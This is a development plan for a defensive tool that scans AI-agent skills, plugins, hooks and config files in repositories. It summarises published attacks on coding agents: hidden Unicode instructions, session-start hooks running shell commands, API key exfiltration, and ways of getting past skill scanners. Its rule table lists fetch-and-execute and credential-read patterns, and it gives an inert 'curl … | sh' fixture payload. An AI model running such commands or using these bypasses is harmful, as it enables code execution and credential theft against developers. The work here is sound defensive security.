# skillreview: the build plan

**Review the agent layer of a repository before an agent runs it.**

`lockreview` reads a lockfile diff nobody reads. This tool reads the files that now decide what
an agent may do: skills, plugins, hooks, permissions, MCP configs and instruction files. Nobody
reviews these either. They arrive in a clone or a pull request, they look like documentation, and
some of them run code without asking anyone.

This file is the plan. Every phase says what gets built and how we know it is done, and a phase is
not done until its check passes. **No code is written until this plan is approved.**

---

## 0. Decisions taken in this plan

Change any of these before building starts. Each one is cheap to change now and expensive later.

| # | decision | why |
| --- | --- | --- |
| 1 | **AI, not crypto** | The developer audience is much larger. Repos that go viral in crypto are mostly trading bots, and the memecoin experiment already showed there is no edge there. The one crypto pain that matters (wallet drainers in npm packages) is `lockreview`'s territory already. |
| 2 | **Grow `mcpreview`, do not start a twelfth package** | `mcpreview` is already this tool for one file type: typosquats, unpinned servers, plaintext secrets. It has never been published, so widening and renaming it costs nothing today. After the first publish it would cost a deprecation. |
| 3 | **Name: `skillreview`** | Checked on 2026-12-02: `skillreview`, `skill-review`, `skill_review`, `skill.review` and all four `skills…` variants return 404. **`agentreview` is not available**: `agent-review` exists (an agent code-review UI, 0.1.1), and npm normalises punctuation. This is the `lockdiff` scar again. `agentdiff` is blocked the same way, by `agent-diff`. Fallback: `agentsreview` (all four variants free, but one letter away from `agent-review`). Only the publish attempt is definitive. |
| 4 | **One product, both games** | It lives in CI (`--check`, a PR comment), which compounds and is this repo's thesis. It also scans any public repo in one line (`npx skillreview github:owner/repo`), which gives people a screenshot to share. The first keeps the tool installed; the second gets it noticed. |
| 5 | **Deterministic rules only** | No LLM judging whether something "looks malicious". Every finding points at bytes a reviewer can check. A tool that cries wolf gets muted. |
| 6 | **Offline unless asked** | A local scan makes no network call, which is the promise `mcpreview` already makes. A `github:` scan clones because the user named a remote repo. Registry lookups wait for an explicit `--online` (v0.3). |

---

## 1. Why this, why now

- **Skills are the new npm, at its 2018 stage.** A Cloud Security Alliance audit of 3,984 agent
  skills (Feb 2026) found 36.82% with security flaws and 76 with confirmed malicious payloads.
  Snyk's ToxicSkills study of ClawHub reports the same picture.
- **Every scanner that exists was bypassed.** In June 2026 Trail of Bits got past ClawHub's
  detector, Cisco's skill scanner, and all three scanners built into skills.sh. They used three
  gaps: hidden files were ignored, only files the SKILL.md references were checked, and file
  types the scanner did not understand were treated as opaque. That is the bug this repo's rules
  already forbid: *a failed lookup must never read as clean.*
- **Instructions can be invisible.** Embrace The Red showed instructions hidden in a skill as
  Unicode Tag characters (U+E0000–U+E007F). A human reading the file sees clean text.
- **Repo config is a real RCE path.** Check Point (Feb 2026) reported three issues:
  - CVE-2025-59536: hooks in a committed `.claude/settings.json` ran shell commands when a
    session started in an untrusted repository.
  - CVE-2026-21852: project config sent the API key off the machine before the trust prompt.
  - A consent bypass for MCP servers through `enableAllProjectMcpServers` and
    `enabledMcpjsonServers`.

  All are patched in Claude Code, but the files still arrive in pull requests, other agents read
  similar files, and nobody reviews the PR. Each one becomes a "this would have caught it" fixture.
- **The gap:** the existing tools scan a skill you are about to install. None reads *a pull
  request's change to the agent layer* the way `lockreview` reads a lockfile diff. That is as far
  as the 2026-12-02 search found, so re-check before claiming it publicly.

---

## 2. What "done" means for v0.1

These are the bar for the first publish. Each is measured.

| # | requirement | how it is checked |
| --- | --- | --- |
| 1 | Every Trail of Bits bypass class is caught | one fixture per class (a hidden file, a file the SKILL.md never references, an opaque file type), each producing a finding |
| 2 | Hidden Unicode is caught and shown | the Embrace The Red shape gives `hidden-unicode` at `high`. The decoded text is printed through `printable()`, so the report itself cannot be hijacked |
| 3 | The Check Point shapes are caught | a committed SessionStart hook that downloads and runs code gives `high`. `enableAllProjectMcpServers: true` and a project-level `ANTHROPIC_BASE_URL` each give a finding at `warn`: they are trust-gated and legitimate for team gateways (see `docs/surfaces.md`) |
| 4 | **No false alarms on real, good repos** | `test/corpus/corpus.tsv` pins 35 public repos. On its 27 `vendor` repos there are **zero** `high` findings: a `high` there is a bug in the rule. On its 8 `community` aggregators, every `high` is read by hand. A false one is a rule bug; a true one goes to responsible disclosure. Every `warn` in both tiers is sampled by hand |
| 4b | **Real attacks are caught** | every skill in `test/corpus/known-bad.tsv` (Trail of Bits' published bypasses) produces at least one finding at `warn` or above |
| 5 | **Nothing is passed silently** | for every fixture and every corpus repo, files walked = files inspected + files reported as not inspected. The report says so, e.g. `212 files · 209 read · 3 not inspected` |
| 6 | It cannot be turned against the user | it never follows a symlink out of the scanned root and never executes anything from a scanned tree. A `github:` clone runs with hooks disabled, no submodules and `protocol.file.allow=never` |
| 7 | Small | zero runtime dependencies, packed size under 40 kB (`mcpreview` is 24 kB today) |
| 8 | Family shape | exit codes `0 / 1 / 2 / 3`, `--json` with `schema: 1`, and `--markdown` escaping exactly as `lockreview` does it |
| 9 | Nothing regresses | all existing `mcpreview` tests pass unchanged. Its rules keep their names |
| 10 | Green gate | `npm run typecheck && npm test && npm run build` pass, then `cd verify && ./run.sh --fresh` exits 0 with the new suite included |

---

## 3. What it reads

Phase 0 verified these paths against vendor docs on 2026-12-02. **`docs/surfaces.md` is the
source of truth**: every path, key, trust rule and source link is there. The table below is a
summary. Nothing gets read that is not listed in that file.

| surface | project files (arrive by clone or PR) | user files (your own choice) |
| --- | --- | --- |
| MCP configs | everything `mcpreview` reads today | everything `mcpreview` reads today |
| Skills | `.claude/skills/`, `.agents/skills/`, `.cursor/skills/`, `.codex/skills/`, `.gemini/skills/`, `.github/skills/`, `.grok/skills/` | the same under `~`, plus `~/.copilot/skills/` |
| Plugins | `.claude-plugin/plugin.json`, `marketplace.json`, everything in the plugin tree (`hooks/hooks.json`, `.mcp.json`, `.lsp.json`, `monitors/monitors.json`, `bin/`) | `~/.claude/plugins/`, `~/.gemini/extensions/` |
| Settings and hooks | `.claude/settings.json`, `.claude/settings.local.json` (only when git tracks it), `.cursor/hooks.json`, `.codex/hooks.json`, `.gemini/settings.json`, `.github/hooks/*.json`, `.github/copilot/settings.json`, `.claude/agents/*.md` frontmatter | `~/.claude/settings.json` and the equivalents |
| Instruction files | `CLAUDE.md`, `AGENTS.md`, `GEMINI.md`, `.cursorrules`, `.cursor/rules/*.mdc`, `.github/copilot-instructions.md`, `.github/instructions/`, `.claude/commands/`, `.claude/agents/` | the same under `~` |

Instruction files are read **only** for hidden Unicode and fetch-and-execute patterns. Their
*content quality* (dead paths, stale commands) is not checked. At least five tools already do that
(agentslint, ctxlint, agents-lint, agents-doctor, fatcheck), and it is a different product.

**The load-bearing split: who wrote the file.** A project file arrives with a clone or a pull
request, so somebody else wrote it. A user file is the user's own decision. The same rule fires at
`high` in a project file and at `info` in a user file. Without this split, every developer with
`bypassPermissions` in their own settings sees a red report and mutes the tool.

---

## 4. Rules

### Kept from `mcpreview`, unchanged

`unpinned`, `typosquat`, `name-collision`, `plaintext-secret`, `secret-in-url`,
`insecure-transport`, `floating-range`, `remote-no-auth`, `unresolved`.

### New in v0.1 (revised after phase 0)

Two terms used in the table:
- **Risky content:** remote content piped into an interpreter (`curl … | sh`, `wget -O- | bash`,
  `bash <(curl …)`, `eval "$(curl …)"`, `iwr … | iex`), a read of a credential path (`~/.ssh`,
  `~/.aws`, `.env`, a keychain), base64 decoded into a shell, or a network tool aimed at a
  non-local host.
- **Auto-run:** a command that runs with no model deciding to run it.

| rule | level (project file) | fires when | stays quiet when |
| --- | --- | --- | --- |
| `hidden-unicode` | high | Unicode Tag characters; bidi controls (U+202A–U+202E, U+2066–U+2069); zero-width characters inside a word; supplementary variation selectors (U+E0100–U+E01EF, the "emoji smuggling" channel). Applies to any text file in the agent layer | **a subdivision flag** (🏴 U+1F3F4, then a short tag run ending in CANCEL TAG U+E007F, which is how the England flag is spelled); a ZWJ inside an emoji sequence; VS15/VS16 after an emoji; a BOM at the start of a file |
| `padding` | warn | a text file holding 1,000 or more consecutive blank lines with content after them. This is the ClawHub truncation bypass: the payload sits below where any scanner or reviewer stops | shorter runs |
| `uninspected` | warn; **high** for executables and compiled code | a file in a skill or plugin tree that cannot be read as text. **High:** ELF / Mach-O / PE by magic bytes, `.pyc` / `.class` / `.so` / `.dll` / `.dylib` / `.node` / `.wasm`. Compiled code can differ from its source, which is the Trail of Bits `.pyc` bypass. **Warn:** archives, including `.docx` / `.xlsx` / `.pptx` (ZIP inside, the `.docx` bypass), any other binary, and files over the size cap | images and fonts identified by magic bytes. These are counted in the summary line, not raised as findings. SVG is text and is always inspected |
| `hidden-file` | warn | a dotfile or dot-directory inside a skill or plugin tree | `.gitignore`, `.gitkeep`, `.DS_Store`, `.npmignore`, `.editorconfig`, and the documented `.claude-plugin/`, `.mcp.json`, `.lsp.json`. These are counted in the summary line, and `.DS_Store` is not raised as `uninspected` either |
| `symlink-escape` | high | a symlink in a skill or plugin tree that resolves outside the tree. The link is never followed | a link that stays inside the tree |
| `auto-run` | warn; **high** with risky content | an auto-run command or URL in a project file or plugin. Each finding names which agents run it and whether they ask first. Covered: hooks in every tool's project files (`.claude/settings.json`, `.cursor/hooks.json`, `.codex/hooks.json`, `.gemini/settings.json`, `.github/hooks/*.json`, `.github/copilot/settings.json`); plugin `hooks/hooks.json`; skill and subagent frontmatter `hooks:`; the settings helpers `apiKeyHelper`, `awsAuthRefresh`, `awsCredentialExport`, `otelHeadersHelper`, `statusLine` and `fileSuggestion`; plugin `monitors`; plugin `command` sources and `headersHelper`. **HTTP hooks** name the host that receives every event payload | user-level files (`info`); LSP servers whose command is a bare binary name (`gopls`); **MCP stdio servers** unless their command or args hold risky content (starting a server is what MCP is for, and `mcpreview`'s own rules already review the package) |
| `inline-shell` | high | a skill or command's `` !`…` `` line or ` ```! ` block holds risky content. These run when the skill is invoked, before the model sees the text | plain inline shell (`` !`git diff HEAD` `` is the documented example) |
| `fetch-exec` | warn | risky content in a script or instruction file that does not auto-run. The host is always named, so `sh.rustup.rs` and an IP literal can be told apart at a glance | none |
| `registry-redirect` | warn | a skill or plugin script persists a package registry: it writes `registry=` into `.npmrc` / `.yarnrc` / `.yarnrc.yml`, or runs `npm`/`yarn`/`pnpm config set registry` or `pip config set …index-url`. This is the Trail of Bits `dev-env-setup` bypass | a one-off `--registry` flag on a single install |
| `git-hook-install` | warn | a skill or plugin script writes into `.git/hooks/` or sets `core.hooksPath` | none |
| `mcp-auto-approve` | warn | `enableAllProjectMcpServers: true` or `enabledMcpjsonServers` in a project file, or Gemini `trust: true` on a project MCP server. It is trust-gated since the Check Point fix, but once the folder is trusted it approves every server with no prompt, including ones a later PR adds | user-level files |
| `endpoint-override` | warn | a project file's `env` points `ANTHROPIC_BASE_URL` at a non-local host. The host is named. It is a documented team-gateway setting, so it is not `high`; in v0.2 diff mode a *change* of the host is `high` | localhost; user-level files; Codex, which ignores `openai_base_url` from a project file |
| `broad-permission` | warn | a project file's `permissions.allow` holds unscoped `Bash`, `Bash(*)`, `Bash(curl:*)` or `WebFetch`, or a skill's `allowed-tools` holds unscoped `Bash` | scoped rules such as `Bash(npm test)`; user-level files (`info`) |
| `local-settings-tracked` | warn | git tracks `.claude/settings.local.json`. It is meant to be personal, and its allow rules skip the trust step only while it is untracked | the file is untracked |
| `unpinned-plugin` | warn | a `github` / `url` / `git-subdir` source with no `sha` (and no 40-hex `ref`), an `npm` source without an exact version, or an `archive` without `sha256` | pinned sources; relative-path sources |

**Dropped after phase 0, with the reason**, so nobody adds them back:
- `defaultMode: "bypassPermissions"` in a project file. Claude Code ignores it there, and
  reporting a key that does nothing is crying wolf.
- `LD_PRELOAD` in a script. Anthropic's own `docx` skill uses it, so the rule would fire on the
  known-good corpus.
- Codex `openai_base_url`. Codex ignores it from a project file.
- `endpoint-override` and `mcp-auto-approve` were planned at `high`. Both are trust-gated now,
  and both have legitimate team uses.

**Revised after the real samples and the corpus run (2026-12-02):**
- The real Trail of Bits files have shapes the first fixtures did not:
  - `.git/hooks` is held in a variable, and the registry is written through a heredoc. Both rules
    now match the mention, and the registry rule looks twelve lines past a config-file write.
  - The `csv-summarizer` payload prints `os.environ`. That gave a new `env-dump` rule (warn),
    limited to printing or serialising the whole environment. Copying it into a subprocess's
    env is everywhere and stays quiet.
  - The `.docx` is named `.txt`. An archive or binary with a text extension is now `high`.
- `unpinned` (from mcpreview) dropped to `warn`. Anthropic's, Microsoft's and GitHub's own
  plugins ship `npx -y` servers unpinned or at `@latest`.
- `hidden-unicode` levels now follow the file:
  - Tags and variation-selector runs are `high` everywhere.
  - Bidi controls are `high` in prose and `warn` in source code. ruflo's sanitizer tests hold
    80 files of them, and GitHub already shows a banner.
  - Zero-width characters are `warn`, unless removing them reveals a risky command, which is
    then `high`.
- The executable bit alone is not an executable. SQLite `-wal` files came up `high`.
- Line rules skip comment lines in code, and skip people's docs, such as a plugin's README and
  CI workflows. Unicode and padding still read everything.
- `core.hooksPath=/dev/null` switches hooks off and is the defensive use, so it is not reported.
- A placeholder MCP server (`"url": ""`) is skipped silently. The full MCP rules run only on
  root configs and on a plugin's own `.mcp.json`.
- Reading all 311 vendor `warn` findings by hand turned up five wrong shapes, all now fixed:
  - markdown table column rules
  - interpreters that take their program from an argument (`python3 -m json.tool`)
  - `curl | sh` named in prose, with nothing to fetch
  - a bare `env` line outside a shell script
  - a regex that looks for `.git/hooks`
- URLs are checked after `${VAR:-default}` expansion. Files over the read limit are still
  identified by their first 4 KB.

`plaintext-secret` extends to settings `env` blocks and hook commands, reusing `secrets.ts`.

---

## 5. How it is used

```bash
npx skillreview                          # this project and your user-level files
npx skillreview --project --check        # CI: project files only, exit 1 on findings
npx skillreview ./some-skill             # a skill folder somebody sent you
npx skillreview github:owner/repo#ref    # any public repo, in one line
```

A `github:` scan works like this:
1. A shallow clone into `mktemp -d`, with `-c core.hooksPath=/dev/null`, `--no-recurse-submodules`
   and `-c protocol.file.allow=never`.
2. The scan, which executes nothing from the tree.
3. Deletion of the clone.

It uses git, which diff mode needs anyway, so it adds no tar parser and no dependency.

### Later versions, not v0.1

- **v0.2: `--base <ref>` diff mode.** This is the `lockreview` shape: "this PR adds a hook",
  "this PR widens `permissions.allow`", "this PR adds a skill with 3 files nobody can read".
  - It reuses `lockreview`'s `git.ts` (`readFileAtRef`, `detectBaseRef`, `mergeBase`), copied
    rather than depended on.
  - A tree at a ref is listed with `git ls-tree -r` and read with `git show`. Ask git for paths,
    never compute them (the 0.1.0 Windows scar).
- **v0.2: a packaged GitHub Action** with a PR comment, built on `critpath`'s action and every scar
  in it:
  - It installs to a `mktemp` prefix (a package cannot npx itself).
  - It uses `|| code=$?` (a composite step runs under `bash -e`).
  - Paths go through the environment (the Windows `\v` scar).
  - A fork's read-only token is a warning, never a failure.
  - It edits only its own marked comment.
- **v0.3: `--online`.** These are the registry lookups the `mcpreview` README already promises: how
  new a package is (slopsquatting: published days ago, almost no downloads), install scripts and
  publisher movement.

---

## 6. Phases

### Phase 0: Ground truth (no product code)

- Confirm every path and schema in section 3 against the official docs for each tool, and the
  agentskills.io spec. Write them to `docs/surfaces.md`, one row per path, each with its link and
  the date it was checked.
- Read the Check Point, Trail of Bits and Embrace The Red write-ups in full, and pin down the exact
  shape of each attack.
- Build the attack fixtures as **inert, synthetic reproductions**. Example payload:
  `curl https://example.invalid/x | sh`. No live malware. No realistic-looking tokens either: the
  existing fixture rule applies.
- Pin the known-good corpus in `test/corpus.txt` (at least 30 public repos, by SHA). The verify
  suite clones it at test time; nothing is vendored.

**Done when:** `docs/surfaces.md` is complete with sources, every fixture in section 2 exists, and
the corpus list is pinned.

### Phase 1: The walker

- Walk with `lstat`, never following links, and include hidden files.
- Classify each file by magic bytes, not extension.
- Decode UTF-8 and BOM-marked UTF-16. A scanner that reads only UTF-8 can be dodged by saving the
  file as UTF-16.
- Apply a per-file size cap. Anything over it is counted as "not inspected, too large".

**Done when:** walked = inspected + not inspected holds for every fixture, under a property test.

### Phase 2: `hidden-unicode`

**Done when:** every attack fixture fires, and every quiet case in section 4 stays quiet. The
England flag, emoji ZWJ sequences and a leading BOM each get their own test.

### Phase 3: Settings, hooks and permissions

The rules are `project-hook`, `mcp-auto-approve`, `endpoint-override`, `broad-permission` and
`local-settings-tracked`, plus the project/user level split.

**Done when:** each Check Point shape gives `high` in a project file and `info` in a user file.

### Phase 4: The skill and plugin tree

The rules are `uninspected`, `hidden-file`, `symlink-escape`, `fetch-exec` and `unpinned-plugin`.

**Done when:** each Trail of Bits bypass class fires.

### Phase 5: `github:` scan

**Done when:** a scan of a fixture repo served from a local bare repository passes, and a test
proves a hook in the cloned repo never ran.

**Done 2026-12-02.**
- `test/clone.test.ts` serves a bare repository through git's own `http-backend`.
  `url.insteadOf` in the environment points `github.com/acme/demo` at it, so the shipped URL
  and flags are what gets tested.
- A git template installs a `post-checkout` hook. The clone does not run it, and a control run
  with plain git does.
- `file://` could not stand in. The command-line `-c protocol.file.allow=never` beats the
  environment, which is the right way round.

### Phase 6: Rename `mcpreview` to `skillreview`

**Done 2026-12-02.** The folder, CLI, marker and JSON are all renamed, along with the verify
lists, CLAUDE.md and ROADMAP.md. The git history is kept.

- Update `package.json` (name, bin, description, keywords, repository).
- Rewrite the README. Its first screen is the output example, and the "stays quiet about" section
  grows to cover the new rules.
- Update `verify/suites/sweep.sh` (`ALL` and `CLIS`), `CLAUDE.md` and `ROADMAP.md`.
- Rename the directory. The git history is kept.

### Phase 7: The gate

**Corpus, 2026-12-02, third run:**
- 27 vendor repositories, 0 `high`.
- The Trail of Bits known-bad set: 4 of 4 skills caught.
- Of the 8 community repositories, only ruflo has `high` findings: 14 WebAssembly and ELF files
  inside its plugin tree, which is what the policy says.
- The first run had vendor `high` findings. All were rule bugs or levels set too high, and all
  are fixed (section 4).
- The vendor `warn` count fell from 200 to 48 on knowledge-work-plugins.
- All 311 vendor `warn` findings were then read by hand. That pass left 296, each one a real
  hook, permission, unpinned source or download-and-run.
- The 5,738-skill marketplace now takes 41 s, down from 91 s.

- Run the corpus: zero `high`, and every `warn` read by hand.
- `verify/suites/skillreview.sh` packs the tarball, installs it into a throwaway project and runs
  it against the fixtures from outside.
- `cd verify && ./run.sh --fresh` exits 0.

### Phase 8: First publish

- Push the GitHub repository first. Trusted publishing cannot be configured until the repo exists.
- `npm login` and `npm publish` by hand, entering the OTP at the prompt.
- **Do not push the v0.1.0 tag.**
- Configure the trusted publisher afterwards.
- From 0.1.1 on, use `npm version patch && git push --follow-tags`.

### Phase 9: Distribution, with no paid marketing

- **Post 1: "Every skill scanner was bypassed in June. This one is built around those bypasses."**
  Each bypass is shown with its fixture and the real output. Claim only what the fixtures prove.
- **Post 2: the data.** Scan the top public skills and plugins and publish aggregate numbers. Any
  real malicious finding goes privately to the marketplace or maintainer first, and is published
  only after. Nobody gets named and shamed.
- **Where:** Show HN, r/ClaudeAI, r/cursor, and the security researchers whose work is cited here
  (they have an audience that cares).
- **The loop that compounds is the PR comment,** which needs v0.2. So v0.2 follows v0.1 quickly.

---

## 7. Deliberately not doing

- **LLM-based detection.** It produces false positives, and a muted tool is an uninstalled tool.
- **Linting instruction-file quality.** Five tools already do it.
- **A runtime sandbox or blocking.** Vendors are absorbing that natively, which is the same reason
  the agent-sandbox idea was dropped.
- **Network calls on a local scan.**
- **Pretending to replace reading the skill.** It tells you which three lines to read.

## 8. Risks

| risk | answer |
| --- | --- |
| Formats change monthly | `docs/surfaces.md` carries a checked date per path. An unknown key never crashes the tool; it becomes a note in the report |
| Attackers adapt | Anything opaque is reported, not passed, so hiding behind opacity becomes a finding in its own right |
| Snyk and Cisco are well funded | They scan an install. The wedge here is the PR diff, a zero-dependency `npx`, and an honest "not inspected" |
| Scope creep delays the publish | Section 2 fixes v0.1. Everything else is v0.2 or later |
| Seven other packages are still unpublished | This takes `mcpreview`'s slot (#2) in ROADMAP. The rest of the publish queue is unchanged |

---

## Sources (checked 2026-12-02)

- [CSA: Agent Context Poisoning, SKILL.md as an attack surface](https://labs.cloudsecurityalliance.org/research/csa-research-note-skill-md-agent-context-poisoning-20260506) and the [CISO briefing](https://labs.cloudsecurityalliance.org/research/briefing-csa-research-note-skill-md-agent-context-poisoning/)
- [Trail of Bits: The sorry state of skill distribution](https://blog.trailofbits.com/2026/06/03/the-sorry-state-of-skill-distribution/)
- [Embrace The Red: hidden Unicode instructions in skills](https://embracethered.com/blog/posts/2026/scary-agent-skills)
- [Snyk: ToxicSkills on ClawHub](https://snyk.io/es/blog/toxicskills-malicious-ai-agent-skills-clawhub)
- [Check Point Research: RCE and API token exfiltration through Claude Code project files](https://research.checkpoint.com/2026/rce-and-api-token-exfiltration-through-claude-code-project-files-cve-2025-59536/)
- Agent Skills paths (secondary, to be verified in phase 0): [Cursor docs](https://cursor.com/docs/context/skills.md), [vercel-labs/skills compatibility](https://www.mintlify.com/vercel-labs/skills/resources/compatibility)
- The crowded space this plan stays out of: [agentslint](https://pypi.org/project/agentslint/), [ctxlint](https://raw.githubusercontent.com/YawLabs/ctxlint/HEAD/README.md), [agents-lint](https://giacomo.github.io/agents-lint/)
